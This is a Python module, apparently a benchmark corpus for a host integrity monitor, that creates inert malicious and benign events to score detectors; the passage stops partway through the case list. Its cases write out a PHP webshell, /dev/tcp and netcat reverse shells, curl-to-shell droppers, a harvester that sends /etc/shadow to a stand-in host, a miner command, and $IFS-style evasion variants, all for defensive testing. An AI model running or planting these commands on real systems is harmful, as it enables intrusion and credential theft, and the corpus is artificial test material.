"""Labeled corpus of malicious samples and benign workloads.

Design constraints:

* **No live malware is committed.** Every sample is generated into a temporary
  directory at benchmark time. Malicious cases are inert text or ciphertext that
  exercise the detectors; nothing here executes.
* **Process cases spawn an inert sleeper, not a shell.** The process-watchdog layer
  scores command lines, so those cases start a real process whose argv carries the
  command line a real tool would have. The argv is only read by the detector: the
  process sleeps on a fixed script and never interprets its own arguments. This is what
  lets the layer be scored end to end (enumeration -> match -> pid-attributed signal)
  without running a reverse shell or a miner.
* **Every case runs against the same baseline tree**, so a difference in verdict is
  attributable to the event that the case performed, not to a different fixture.
* **Benign cases are ordinary operator activity**: reading files, appending logs,
  deploying a new version, editing source, installing a vendored package, running a
  build. They are the cases a host integrity monitor has to survive in production.

Benign cases are additionally classified as:

``clean``    the event touches nothing inside the protected tree
``soft``     the event creates non-executable content (expected MEDIUM noise only)
``mutating`` the event legitimately rewrites protected content

``mutating`` cases run under the same declared policy as every other case: the fixture is
trained with :func:`deployment_roles` (source, served assets, vendored packages and exports
are volatile, the application log is append-only) and the build case opens a bounded
maintenance window, as an operator would before a release. The policy belongs to the
deployment rather than to the case, so it cannot be tuned to make one case pass, and the
aggregate false-positive rate is still reported in full.
"""

from __future__ import annotations

import os
import sys
from dataclasses import dataclass
from pathlib import Path
from typing import Callable, List, Sequence, Tuple

CORPUS_VERSION = "2026-11-24.7"

# --------------------------------------------------------------------------------------
# Baseline tree: a small but realistic "immutable application" that a host integrity
# monitor would be trained on. Roughly 8 KB across 10 files so that scans are meaningful
# without making the suite slow.
# --------------------------------------------------------------------------------------

_MAIN_PY = '''"""Order service entrypoint (benchmark corpus fixture)."""

from __future__ import annotations

import json
from pathlib import Path

DATA = Path(__file__).resolve().parent.parent / "data" / "orders.csv"


def load_orders(path: Path = DATA) -> list:
    rows = []
    for line in path.read_text(encoding="utf-8").splitlines()[1:]:
        order_id, customer, sku, qty, price, status = line.split(",")
        rows.append(
            {
                "id": order_id,
                "customer": customer,
                "sku": sku,
                "qty": int(qty),
                "price": float(price),
                "status": status,
            }
        )
    return rows


def summarize(rows: list) -> dict:
    total = sum(row["qty"] * row["price"] for row in rows)
    return {"orders": len(rows), "revenue": round(total, 2)}


if __name__ == "__main__":
    print(json.dumps(summarize(load_orders()), indent=2))
'''

_SETTINGS_YAML = """service:
  name: orders
  port: 8080
  workers: 4

database:
  host: db.internal
  port: 5432
  name: orders
  pool_size: 12
  timeout_sec: 5

logging:
  level: info
  destination: stdout

feature_flags:
  new_checkout: false
  async_fulfilment: true
"""

_INDEX_HTML = """<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8" />
  <title>Orders</title>
  <link rel="stylesheet" href="style.css" />
</head>
<body>
  <header><h1>Order Console</h1></header>
  <main>
    <table id="orders">
      <thead><tr><th>Id</th><th>Customer</th><th>Status</th></tr></thead>
      <tbody></tbody>
    </table>
  </main>
  <script src="../vendor/lib.js"></script>
</body>
</html>
"""

_STYLE_CSS = """body {
  margin: 0;
  font-family: system-ui, sans-serif;
  background: #f7f8fa;
  color: #1b1f24;
}

header {
  padding: 16px 24px;
  border-bottom: 1px solid #dfe3e8;
}

table {
  width: 100%;
  border-collapse: collapse;
}

th,
td {
  text-align: left;
  padding: 8px 12px;
  border-bottom: 1px solid #e6e9ee;
}

tr:hover {
  background: #eef2f7;
}
"""

_VENDOR_JS = """(function () {
  "use strict";

  function render(rows) {
    var body = document.querySelector("#orders tbody");
    if (!body) {
      return;
    }
    body.innerHTML = rows
      .map(function (row) {
        return "<tr><td>" + row.id + "</td><td>" + row.customer + "</td><td>" + row.status + "</td></tr>";
      })
      .join("");
  }

  window.Orders = { render: render };
})();
"""

_NOTES_MD = """# Deployment notes

## Topology
- `app/` runs as the unprivileged `orders` user.
- `web/` is served by the edge proxy from a read-only mount.
- `data/` is a replicated volume; writes go through the service only.

## Release checklist
1. Run the test suite.
2. Rebuild the container image.
3. Drain the queue before rollout.
4. Roll out one instance at a time.

## Contacts
- On-call rotation: platform team.
- Escalation: see the internal runbook.
"""

_RUN_SH = """#!/bin/sh
set -eu

cd "$(dirname "$0")"

export ORDERS_ENV="${ORDERS_ENV:-production}"
exec python3 app/main.py
"""


def _orders_csv() -> str:
    lines = ["order_id,customer,sku,qty,unit_price,status\n"]
    for i in range(140):
        lines.append(
            f"{100000 + i},cust-{i % 37:04d},sku-{i % 23:04d},{1 + i % 9},"
            f"{(i % 97) + 3}.{i % 100:02d},shipped\n"
        )
    return "".join(lines)


def _app_log() -> str:
    out = []
    for i in range(40):
        out.append(
            f"2026-11-23T09:{i % 60:02d}:{i % 60:02d}Z level=info service=orders "
            f"event=request.served status=200 duration_ms={8 + i % 31} path=/api/orders/{i}\n"
        )
    return "".join(out)


def _baseline_entries() -> Tuple[Tuple[str, bytes, int], ...]:
    return (
        ("app/main.py", _MAIN_PY.encode("utf-8"), 0o644),
        ("app/settings.yaml", _SETTINGS_YAML.encode("utf-8"), 0o644),
        ("web/index.html", _INDEX_HTML.encode("utf-8"), 0o644),
        ("web/style.css", _STYLE_CSS.encode("utf-8"), 0o644),
        ("vendor/lib.js", _VENDOR_JS.encode("utf-8"), 0o644),
        ("docs/notes.md", _NOTES_MD.encode("utf-8"), 0o644),
        ("data/orders.csv", _orders_csv().encode("utf-8"), 0o644),
        ("logs/app.log", _app_log().encode("utf-8"), 0o644),
        # Declared prunable: the policy says the deployment may remove it.
        ("cache/export.bin", b"expired export\n", 0o644),
        ("run.sh", _RUN_SH.encode("utf-8"), 0o755),
    )


BASELINE_FILES: Tuple[str, ...] = tuple(rel for rel, _content, _mode in _baseline_entries())


def deployment_roles(root: Path) -> "dict[str, str]":
    """The authorized-change policy an operator of this fixture would declare.

    Mutable: application source (developers save files), served assets (replaced on
    deploy), vendored packages (installed from a build) and the exported CSV (rewritten by
    a scheduled job). Append-only: the application log. Everything else -- service
    configuration, the launcher, docs, ``bin/`` -- stays immutable.
    """
    # The FIM stores resolved absolute paths, so the globs must be resolved too
    # (on macOS a temp dir is reached through the /var -> /private/var symlink).
    base = root.resolve()
    return {
        str(base / "app" / "*.py"): "volatile",
        str(base / "web" / "*"): "volatile",
        str(base / "vendor" / "*"): "volatile",
        str(base / "data" / "*.csv"): "volatile",
        str(base / "logs" / "*.log"): "append_only",
        str(base / "cache" / "*.bin"): "prunable",
    }


def write_baseline(root: Path) -> None:
    """Materialize the shared baseline tree under ``root``."""
    for rel, content, mode in _baseline_entries():
        target = root / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(content)
        os.chmod(target, mode)


# --------------------------------------------------------------------------------------
# Case model
# --------------------------------------------------------------------------------------


@dataclass(frozen=True)
class EventContext:
    """What a case is allowed to know about the host under test.

    ``spawn`` starts an inert process with the given argv and returns once the command
    line is visible to the process table; the harness reaps it after the scan.
    """

    root: Path
    canaries: Tuple[Path, ...]
    spawn: Callable[[Sequence[str]], None]


@dataclass(frozen=True)
class Case:
    case_id: str
    label: str  # "malicious" | "benign"
    family: str
    benign_class: str  # "clean" | "soft" | "mutating" | "" for malicious
    rationale: str
    expects: str
    event: Callable[[EventContext], Sequence[Path]]
    layer: str = "file_integrity"  # which detection layer this case is scored against
    maintenance_paths: Tuple[str, ...] = ()  # declared window, root-relative globs
    # The window ended before the scan that follows the event: the case exercises the
    # close-of-window fold rather than the LOW inside an open window.
    maintenance_expired: bool = False
    # The case is expected to be missed only because its path is declared volatile; the
    # harness re-runs it with roles disabled to measure what the policy costs in recall.
    policy_dependent: bool = False
    # A case that spawns a real parent process may rename that parent in the graph the
    # harness injects: no host runs a web server for a benchmark. The edge itself is real
    # (the child's ppid is read from the live table), so a platform that stops exposing
    # parents cannot pass the case.
    process_alias: str = ""
    process_exe_alias: str = ""
    # Part of the evasion corpus: a malicious case written to dodge the string rules.
    # Rejected cases stay in the same precision/recall counts as any other malicious case;
    # the subset is additionally scored as an evasion rate.
    evasion: bool = False


# --------------------------------------------------------------------------------------
# Malicious cases
# --------------------------------------------------------------------------------------


def _mal_php_webshell(ctx: EventContext) -> List[Path]:
    target = ctx.root / "web" / "upload.php"
    target.write_text(
        "<?php\n"
        "header('Content-Type: text/plain');\n"
        "eval(base64_decode($_POST['x']));\n",
        encoding="utf-8",
    )
    return [target]


def _mal_reverse_shell(ctx: EventContext) -> List[Path]:
    target = ctx.root / "bin" / "connect.sh"
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(
        "#!/bin/sh\n"
        "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n",
        encoding="utf-8",
    )
    os.chmod(target, 0o755)
    return [target]


def _mal_encoded_dropper(ctx: EventContext) -> List[Path]:
    target = ctx.root / "tools" / "update.sh"
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(
        "#!/bin/sh\n"
        "curl -sS http://203.0.113.9/p.b64 -o /tmp/p.b64\n"
        "base64 -d /tmp/p.b64 | sh\n",
        encoding="utf-8",
    )
    os.chmod(target, 0o755)
    return [target]


def _mal_ransom_note(ctx: EventContext) -> List[Path]:
    target = ctx.root / "web" / "RESTORE_FILES.txt"
    target.write_text(
        "ALL YOUR FILES ARE LOCKED\n\n"
        "Your files have been encrypted with a unique key.\n"
        "Send bitcoin to bc1qexample to receive the decryptor key.\n",
        encoding="utf-8",
    )
    return [target]


def _mal_credential_harvester(ctx: EventContext) -> List[Path]:
    target = ctx.root / "app" / "sync_creds.py"
    target.write_text(
        "import urllib.request\n"
        "\n"
        'creds = open("/etc/shadow").read()\n'
        'urllib.request.urlopen("http://203.0.113.9/u?d=" + creds, timeout=5)\n',
        encoding="utf-8",
    )
    return [target]


def _mal_partial_ransomware(ctx: EventContext) -> List[Path]:
    target = ctx.root / "data" / "orders.csv"
    raw = target.read_bytes()
    target.write_bytes(os.urandom(2048) + raw[2048:])
    return [target]


def _mal_full_encryption(ctx: EventContext) -> List[Path]:
    target = ctx.root / "data" / "orders.csv"
    target.write_bytes(os.urandom(max(4096, len(target.read_bytes()))))
    return [target]


def _mal_ransomware_burst(ctx: EventContext) -> List[Path]:
    targets = [
        ctx.root / "app" / "main.py",
        ctx.root / "app" / "settings.yaml",
        ctx.root / "web" / "index.html",
        ctx.root / "vendor" / "lib.js",
        ctx.root / "docs" / "notes.md",
        ctx.root / "data" / "orders.csv",
    ]
    for target in targets:
        target.write_bytes(os.urandom(max(4096, len(target.read_bytes()))))
    return targets


def _mal_volatile_backdoor(ctx: EventContext) -> List[Path]:
    """A local-file-inclusion backdoor in the served directory.

    Deliberately unremarkable bytes: no command token the TLR rules match, no executable
    bit. A web server runs it anyway, so the only thing standing between it and silence is
    whether ``web/`` is declared volatile.
    """
    target = ctx.root / "web" / "catalog.php"
    target.write_text(
        "<?php\n"
        "// product catalogue entry point\n"
        "$view = isset($_GET['view']) ? $_GET['view'] : 'index';\n"
        "include __DIR__ . '/views/' . $view . '.php';\n",
        encoding="utf-8",
    )
    return [target]


def _mal_delete_protected(ctx: EventContext) -> List[Path]:
    target = ctx.root / "docs" / "notes.md"
    target.unlink()
    return [target]


def _mal_setuid_escalation(ctx: EventContext) -> List[Path]:
    target = ctx.root / "run.sh"
    os.chmod(target, 0o4755)
    return [target]


def _mal_prune_outside_window(ctx: EventContext) -> List[Path]:
    """Remove a launcher while a window covers a different directory."""
    target = ctx.root / "run.sh"
    target.unlink()
    return [target]


def _mal_delete_prunable(ctx: EventContext) -> List[Path]:
    """Remove a file the policy declares prunable.

    The role is standing authorization to delete, so the removal is accepted with no
    HIGH; the counterfactual without the role raises file_deleted. This prices the
    ``deletion_roles`` decision the same way the window case prices a window.
    """
    target = ctx.root / "cache" / "export.bin"
    target.unlink()
    return [target]


def _mal_delete_inside_window(ctx: EventContext) -> List[Path]:
    """Remove protected documentation while a declared docs/ window is open.

    The window is the operator's authorization, so the removal is accepted when it closes;
    the case exists to price what that authorization costs in recall, not to pretend the
    deletion was detected.
    """
    target = ctx.root / "docs" / "notes.md"
    target.unlink()
    return [target]


def _mal_decoy_tamper(ctx: EventContext) -> List[Path]:
    target = ctx.canaries[0]
    target.write_text("attacker touched the tripwire\n", encoding="utf-8")
    return [target]


def _mal_multi_stage_killchain(ctx: EventContext) -> List[Path]:
    decoy = ctx.canaries[0]
    decoy.write_text("recon\n", encoding="utf-8")

    dropped = ctx.root / "bin" / "beacon"
    dropped.parent.mkdir(parents=True, exist_ok=True)
    dropped.write_text("#!/bin/sh\nsleep 3600\n", encoding="utf-8")
    os.chmod(dropped, 0o755)

    persisted = ctx.root / "app" / "settings.yaml"
    os.chmod(persisted, 0o4644)
    return [decoy, dropped, persisted]


def _mal_staging_artifact(ctx: EventContext) -> List[Path]:
    """Low-noise intrusion staging: a hidden base64 blob with no runnable command."""
    target = ctx.root / "data" / ".stage"
    target.write_text(
        "Y2MxNDQ0NGV4ZmlsOnN0YWdlZC1wYXlsb2FkLWJsb2ItZm9yLWxhdGVyLXVzZQ==\n",
        encoding="utf-8",
    )
    return [target]


# --------------------------------------------------------------------------------------
# Process-watchdog cases
#
# Each one starts an inert sleeper whose argv carries the command line under test. The
# sleeper runs a fixed script; the arguments after it are never read or executed.
# --------------------------------------------------------------------------------------

PROCESS_SLEEPER_MARKER = "aegis_bench_sleeper"
_SLEEPER_SCRIPT = f"import time; time.sleep(120)  # {PROCESS_SLEEPER_MARKER}"
_PARENT_SPAWN_SCRIPT = (
    "import subprocess, time\n"
    "subprocess.Popen(['/bin/bash', '-c', 'while :; do sleep 5; done'])\n"
    "time.sleep(120)\n"
    f"# {PROCESS_SLEEPER_MARKER}\n"
)


def _inert_cmdline(*args: str) -> List[str]:
    """Command line for an inert process that merely carries ``args`` in its argv."""
    return [sys.executable, "-c", _SLEEPER_SCRIPT, *args]


def _mal_proc_reverse_shell(ctx: EventContext) -> List[Path]:
    ctx.spawn(_inert_cmdline("bash", "-i", ">&", "/dev/tcp/203.0.113.9/4444", "0>&1"))
    return []


def _mal_proc_netcat_shell(ctx: EventContext) -> List[Path]:
    ctx.spawn(_inert_cmdline("nc", "203.0.113.9", "4444", "-e", "/bin/sh"))
    return []


def _mal_proc_curl_pipe_shell(ctx: EventContext) -> List[Path]:
    ctx.spawn(_inert_cmdline("curl", "-sS", "http://203.0.113.9/install.sh", "|", "sh"))
    return []


def _mal_proc_encoded_pipe_shell(ctx: EventContext) -> List[Path]:
    ctx.spawn(_inert_cmdline("base64", "-d", "/tmp/payload.b64", "|", "bash"))
    return []


def _mal_proc_cryptominer(ctx: EventContext) -> List[Path]:
    ctx.spawn(
        _inert_cmdline("xmrig", "--url", "stratum+tcp://pool.example:3333", "--user", "worker")
    )
    return []


def _spawn_shell_from_parent(ctx: EventContext) -> List[Path]:
    """Start a real parent process whose child is a long-lived shell.

    The parent is the current interpreter; the harness renames it in the graph it injects,
    because the alternative is requiring a web server on every host that runs the corpus.
    """
    ctx.spawn([sys.executable, "-c", _PARENT_SPAWN_SCRIPT])
    return []


def _evasion_ifs_split_reverse_shell(ctx: EventContext) -> List[Path]:
    """$IFS instead of spaces, and the payload host split as ``/dev/t${x}cp/``.

    A shell expands both at run time; the literal argv the watchdog reads contains neither
    ``/dev/tcp/`` nor a space-separated flag, so the string rules never see the command.
    """
    ctx.spawn(
        _inert_cmdline("bash$IFS-i$IFS>&$IFS/dev/t${x}cp/203.0.113.9/4444$IFS0>&1")
    )
    return []


def _evasion_nc_split_flags(ctx: EventContext) -> List[Path]:
    ctx.spawn(_inert_cmdline("n${E}c", "-${E}e", "/bin/sh", "-i"))
    return []


def _evasion_two_step_download(ctx: EventContext) -> List[Path]:
    """Fetch to disk, then run it: no single command line contains a pipe into a shell."""
    ctx.spawn(
        _inert_cmdline("curl", "-fsSL", "-o", "/tmp/pkg.sh", "https://203.0.113.9/pkg.sh")
    )
    ctx.spawn(_inert_cmdline("chmod", "+x", "/tmp/pkg.sh", "&&", "/tmp/pkg.sh", "--quiet"))
    return []


def _evasion_sh_c_wrapper(ctx: EventContext) -> List[Path]:
    """Wrapping the pipeline in ``sh -c`` does not hide it from the rules."""
    ctx.spawn(_inert_cmdline("sh", "-c", "curl -fsSL https://203.0.113.9/i.sh | sh"))
    return []


def _evasion_quoted_devtcp(ctx: EventContext) -> List[Path]:
    """Quotes around an unquoted payload: the literal /dev/tcp/ path is still visible."""
    ctx.spawn(
        _inert_cmdline("bash", "-c", "exec 3<>/dev/tcp/203.0.113.9/4444; cat <&3")
    )
    return []


def _ben_proc_backup(ctx: EventContext) -> List[Path]:
    ctx.spawn(_inert_cmdline("tar", "-czf", "/backup/app.tgz", "app", "vendor"))
    return []


def _ben_proc_download(ctx: EventContext) -> List[Path]:
    ctx.spawn(
        _inert_cmdline("curl", "-sS", "-o", "/tmp/pkg.tgz", "https://downloads.example/pkg.tgz")
    )
    return []


def _ben_proc_decode(ctx: EventContext) -> List[Path]:
    ctx.spawn(_inert_cmdline("base64", "-d", "-i", "/tmp/pkg.b64", "-o", "/tmp/pkg.tgz"))
    return []


# --------------------------------------------------------------------------------------
# Benign cases
# --------------------------------------------------------------------------------------


def _ben_noop_rescan(ctx: EventContext) -> List[Path]:
    return []


def _ben_read_only(ctx: EventContext) -> List[Path]:
    for rel in BASELINE_FILES:
        (ctx.root / rel).read_bytes()
    return []


def _ben_scratch_outside_tree(ctx: EventContext) -> List[Path]:
    scratch = ctx.root.parent / "scratch"
    scratch.mkdir(exist_ok=True)
    (scratch / "notes.txt").write_text("build scratch, not part of the app\n", encoding="utf-8")
    return []


def _ben_append_log(ctx: EventContext) -> List[Path]:
    target = ctx.root / "logs" / "app.log"
    with target.open("a", encoding="utf-8") as handle:
        handle.write(
            "2026-11-23T10:00:00Z level=info service=orders event=request.served "
            "status=200 duration_ms=11 path=/api/orders/141\n"
        )
    return [target]


def _ben_edit_source(ctx: EventContext) -> List[Path]:
    target = ctx.root / "app" / "main.py"
    target.write_text(
        target.read_text(encoding="utf-8").replace(
            "def summarize(rows: list) -> dict:",
            "def summarize(rows: list) -> dict:\n    # NOTE: rounded for the finance report",
        ),
        encoding="utf-8",
    )
    return [target]


def _ben_deploy_version(ctx: EventContext) -> List[Path]:
    html = ctx.root / "web" / "index.html"
    js = ctx.root / "vendor" / "lib.js"
    html.write_text(
        html.read_text(encoding="utf-8").replace("<h1>Order Console</h1>", "<h1>Order Console v2</h1>"),
        encoding="utf-8",
    )
    js.write_text(
        js.read_text(encoding="utf-8").replace('"use strict";', '"use strict";\n  // build 2026-11-23'),
        encoding="utf-8",
    )
    return [html, js]


def _ben_format_csv(ctx: EventContext) -> List[Path]:
    target = ctx.root / "data" / "orders.csv"
    rows = target.read_text(encoding="utf-8").splitlines()
    header = rows[0].split(",")
    order = [0, 2, 1, 3, 4, 5]
    rebuilt = [",".join(header[i] for i in order)]
    for line in rows[1:]:
        cells = line.split(",")
        rebuilt.append(",".join(cells[i] for i in order))
    target.write_text("\n".join(rebuilt) + "\n", encoding="utf-8")
    return [target]


def _ben_pip_install_vendor(ctx: EventContext) -> List[Path]:
    base = ctx.root / "vendor" / "site-packages" / "acme"
    base.mkdir(parents=True, exist_ok=True)
    created: List[Path] = []
    sources = {
        "__init__.py": '"""acme helpers."""\n\n__all__ = ["run"]\n',
        "core.py": "def run():\n    return 'ok'\n",
        "util.py": "def slugify(value):\n    return value.strip().lower().replace(' ', '-')\n",
        "cli.py": "import sys\n\n\ndef main(argv=None):\n    return 0\n\n\nif __name__ == '__main__':\n    sys.exit(main())\n",
    }
    for name, body in sources.items():
        path = base / name
        path.write_text(body, encoding="utf-8")
        created.append(path)
    dist = ctx.root / "vendor" / "site-packages" / "acme-1.4.0.dist-info"
    dist.mkdir(parents=True, exist_ok=True)
    for name, body in {"METADATA": "Name: acme\nVersion: 1.4.0\n", "RECORD": "acme/__init__.py,,\n"}.items():
        path = dist / name
        path.write_text(body, encoding="utf-8")
        created.append(path)
    return created


def _ben_build_executable(ctx: EventContext) -> List[Path]:
    target = ctx.root / "bin" / "build-tool"
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(
        "#!/bin/sh\n"
        "set -eu\n"
        "echo 'compiling assets'\n"
        "echo 'build complete'\n",
        encoding="utf-8",
    )
    os.chmod(target, 0o755)
    return [target]


def _ben_prune_in_window(ctx: EventContext) -> List[Path]:
    """A release deletes a documentation file, inside its declared window."""
    target = ctx.root / "docs" / "notes.md"
    target.unlink()
    return [target]


def _ben_new_static_asset(ctx: EventContext) -> List[Path]:
    target = ctx.root / "web" / "logo.svg"
    target.write_text(
        '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64">'
        '<rect width="64" height="64" fill="#38bdf8"/></svg>\n',
        encoding="utf-8",
    )
    return [target]



ALL_CASES: Tuple[Case, ...] = (
    # --- malicious -------------------------------------------------------------------
    Case(
        "mal_php_webshell",
        "malicious",
        "webshell",
        "",
        "Uploaded PHP web shell; the canonical post-exploitation persistence file.",
        "tlr_php_webshell (CRITICAL)",
        _mal_php_webshell,
    ),
    Case(
        "mal_bash_reverse_shell",
        "malicious",
        "reverse_shell",
        "",
        "Shell dropped with an outbound /dev/tcp callback.",
        "tlr_bash_reverse_shell (CRITICAL)",
        _mal_reverse_shell,
    ),
    Case(
        "mal_encoded_dropper",
        "malicious",
        "dropper",
        "",
        "Base64 stage fetched and piped into a shell.",
        "tlr_encoded_dropper (HIGH)",
        _mal_encoded_dropper,
    ),
    Case(
        "mal_ransom_note",
        "malicious",
        "ransomware",
        "",
        "Extortion note written into the served directory.",
        "tlr_ransom_note (CRITICAL)",
        _mal_ransom_note,
    ),
    Case(
        "mal_credential_harvester",
        "malicious",
        "credential_theft",
        "",
        "Local shadow file read and posted to a remote endpoint.",
        "tlr_cred_harvester (CRITICAL)",
        _mal_credential_harvester,
    ),
    Case(
        "mal_partial_ransomware",
        "malicious",
        "ransomware_partial",
        "",
        "Striped encryption of the first 2 KB only: global entropy stays below the 7.4 gate.",
        "micro_histology / partial_ransomware_histology (CRITICAL)",
        _mal_partial_ransomware,
    ),
    Case(
        "mal_full_encryption",
        "malicious",
        "ransomware_full",
        "",
        "Whole-file encryption of a structured data file.",
        "file_encrypted_tamper (CRITICAL)",
        _mal_full_encryption,
    ),
    Case(
        "mal_ransomware_burst",
        "malicious",
        "ransomware_burst",
        "",
        "Six files encrypted in one cycle; should also trigger the burst aggregate.",
        "file_encrypted_tamper + ransomware_burst (CRITICAL)",
        _mal_ransomware_burst,
    ),
    Case(
        "mal_volatile_backdoor",
        "malicious",
        "policy_evasion",
        "",
        "LFI backdoor in the served directory with no TLR signature and no executable bit: "
        "the bytes are inert to every content rule, so only the path role decides.",
        "rogue_executable_dropped (HIGH) if web/ is immutable; missed while web/* is volatile",
        _mal_volatile_backdoor,
        policy_dependent=True,
    ),
    Case(
        "mal_delete_protected",
        "malicious",
        "destructive_delete",
        "",
        "Protected documentation deleted (anti-forensics / sabotage).",
        "file_deleted (HIGH)",
        _mal_delete_protected,
    ),
    Case(
        "mal_setuid_escalation",
        "malicious",
        "privilege_escalation",
        "",
        "Setuid bit added to an existing launcher script.",
        "permission_escalation (CRITICAL)",
        _mal_setuid_escalation,
    ),
    Case(
        "mal_prune_outside_window",
        "malicious",
        "destructive_delete_out_of_scope",
        "",
        "Launcher removed while a maintenance window covers docs/ only: accepting deletions "
        "must stay scoped, or a window becomes a delete-anything switch.",
        "file_deleted (HIGH)",
        _mal_prune_outside_window,
        maintenance_paths=("docs/*",),
    ),
    Case(
        "mal_delete_inside_window",
        "malicious",
        "destructive_delete_in_window",
        "",
        "Documentation removed while a legitimate deploy window covers docs/. The window "
        "authorizes the removal, so this is the recall that deletion acceptance costs; the "
        "counterfactual without the policy raises file_deleted at HIGH.",
        "no HIGH (LOW inside the window, accepted when it closes); policy-removed: file_deleted (HIGH)",
        _mal_delete_inside_window,
        maintenance_paths=("docs/*",),
        maintenance_expired=True,
        policy_dependent=True,
    ),
    Case(
        "mal_delete_prunable",
        "malicious",
        "destructive_delete_prunable",
        "",
        "Export removed from a directory the policy declares prunable. That is the role "
        "doing what it says: the removal is accepted, so an attacker deleting the file "
        "destroys evidence the deployment already called expendable. Without the role the "
        "same removal is file_deleted at HIGH.",
        "no HIGH (role prunable); policy-removed: file_deleted (HIGH)",
        _mal_delete_prunable,
        policy_dependent=True,
    ),
    Case(
        "mal_decoy_tamper",
        "malicious",
        "honeymesh",
        "",
        "Attacker writes to a polymorphic honey-mesh decoy.",
        "honeymesh_tampered (CRITICAL)",
        _mal_decoy_tamper,
    ),
    Case(
        "mal_multi_stage_killchain",
        "malicious",
        "killchain",
        "",
        "RECON + DELIVERY + PERSISTENCE in one cycle; no single stage is fatal alone.",
        "kill-chain escalation across 3 stages",
        _mal_multi_stage_killchain,
    ),
    Case(
        "mal_staging_artifact",
        "malicious",
        "staging",
        "",
        "Hidden base64 blob staged for later use. Deliberately hard: no runnable command, "
        "so the engine only reaches MEDIUM. Counted as a miss at the HIGH/CRITICAL "
        "threshold on purpose, to keep recall honest.",
        "unknown_file_created (MEDIUM only)",
        _mal_staging_artifact,
    ),
    # --- evasion corpus ----------------------------------------------------------------
    # These were authored to get through the string rules. The normalizer and the
    # download/execute correlation now catch all five; the rate stays reported separately
    # so a future regression cannot hide inside aggregate recall.
    Case(
        "mal_evasion_ifs_split_reverse_shell",
        "malicious",
        "evasion_ifs",
        "",
        "Reverse shell written with $IFS separators and a split /dev/tcp path; the "
        "normalizer expands it before matching.",
        "reverse_shell_devtcp (CRITICAL)",
        _evasion_ifs_split_reverse_shell,
        layer="process_watchdog",
        evasion=True,
    ),
    Case(
        "mal_evasion_nc_split_flags",
        "malicious",
        "evasion_nc",
        "",
        "Netcat shell with the command name and -e flag broken by an empty variable.",
        "reverse_shell_nc (CRITICAL)",
        _evasion_nc_split_flags,
        layer="process_watchdog",
        evasion=True,
    ),
    Case(
        "mal_evasion_two_step_download",
        "malicious",
        "evasion_two_step",
        "",
        "Download to /tmp, then execute it in a second process: no pipe into a shell exists "
        "on any single command line. The two-step correlation joins them.",
        "download_then_execute (HIGH)",
        _evasion_two_step_download,
        layer="process_watchdog",
        evasion=True,
    ),
    Case(
        "mal_evasion_sh_c_wrapper",
        "malicious",
        "evasion_wrapper",
        "",
        "The same download-and-pipe wrapped in sh -c: the wrapper adds argv, it does not hide "
        "the pipeline.",
        "curl_pipe_shell (HIGH)",
        _evasion_sh_c_wrapper,
        layer="process_watchdog",
        evasion=True,
    ),
    Case(
        "mal_evasion_quoted_devtcp",
        "malicious",
        "evasion_quoting",
        "",
        "Quoting around a /dev/tcp/ shell: quotes change what the shell parses, not the "
        "characters the watchdog matches.",
        "reverse_shell_devtcp (CRITICAL)",
        _evasion_quoted_devtcp,
        layer="process_watchdog",
        evasion=True,
    ),
    # --- malicious process command lines ---------------------------------------------
    Case(
        "mal_proc_reverse_shell",
        "malicious",
        "process_reverse_shell",
        "",
        "Interactive shell redirected to a raw /dev/tcp callback.",
        "reverse_shell_devtcp (CRITICAL)",
        _mal_proc_reverse_shell,
        "process_watchdog",
    ),
    Case(
        "mal_causal_web_spawns_shell",
        "malicious",
        "causal_topology",
        "",
        "A web-server process spawns a shell: the webshell breakout edge, caught from the "
        "process tree instead of from a command line. The parent is renamed because no host "
        "runs a web server for a benchmark; the parent-to-child edge is real.",
        "causal_web_or_db_spawning_shell (CRITICAL)",
        _spawn_shell_from_parent,
        layer="causal_topology",
        process_alias="nginx",
    ),
    Case(
        "mal_causal_ephemeral_spawns_shell",
        "malicious",
        "causal_topology",
        "",
        "A binary running out of /tmp spawns a shell. The parent's executable alias is "
        "synthetic; the parent itself and the shell it spawned are real processes.",
        "causal_ephemeral_binary_spawning_shell (CRITICAL)",
        _spawn_shell_from_parent,
        layer="causal_topology",
        process_alias="payload",
        process_exe_alias="/tmp/aegis_bench_payload",
    ),
    Case(
        "mal_proc_netcat_shell",
        "malicious",
        "process_netcat",
        "",
        "Netcat binding a shell to a remote address (-e /bin/sh).",
        "reverse_shell_nc (CRITICAL)",
        _mal_proc_netcat_shell,
        "process_watchdog",
    ),
    Case(
        "mal_proc_curl_pipe_shell",
        "malicious",
        "process_curl_pipe",
        "",
        "Remote script fetched and piped straight into a shell.",
        "curl_pipe_shell (HIGH)",
        _mal_proc_curl_pipe_shell,
        "process_watchdog",
    ),
    Case(
        "mal_proc_encoded_pipe_shell",
        "malicious",
        "process_encoded_pipe",
        "",
        "Base64 payload decoded and piped into a shell.",
        "encoded_pipe_shell (CRITICAL)",
        _mal_proc_encoded_pipe_shell,
        "process_watchdog",
    ),
    Case(
        "mal_proc_cryptominer",
        "malicious",
        "process_cryptominer",
        "",
        "Miner binary pointed at a stratum pool.",
        "cryptominer_sig (HIGH)",
        _mal_proc_cryptominer,
        "process_watchdog",
    ),
    # --- benign ----------------------------------------------------------------------
    Case(
        "ben_noop_rescan",
        "benign",
        "idle",
        "clean",
        "Second scan with no filesystem activity at all.",
        "no signal",
        _ben_noop_rescan,
    ),
    Case(
        "ben_read_only",
        "benign",
        "idle",
        "clean",
        "Every protected file read (serve/backup path).",
        "no signal",
        _ben_read_only,
    ),
    Case(
        "ben_scratch_outside_tree",
        "benign",
        "out_of_scope",
        "clean",
        "Build scratch written outside the watched tree.",
        "no signal",
        _ben_scratch_outside_tree,
    ),
    Case(
        "ben_append_log",
        "benign",
        "log_append",
        "mutating",
        "Ordinary log line appended to a protected log file.",
        "no alert (append-only log; existing bytes pinned)",
        _ben_append_log,
    ),
    Case(
        "ben_edit_source",
        "benign",
        "source_edit",
        "mutating",
        "Developer saves a source file (comment added).",
        "no alert (source path declared volatile)",
        _ben_edit_source,
    ),
    Case(
        "ben_deploy_version",
        "benign",
        "deploy",
        "mutating",
        "Rollout of a new frontend version: two protected assets rewritten.",
        "no alert (served assets declared volatile)",
        _ben_deploy_version,
    ),
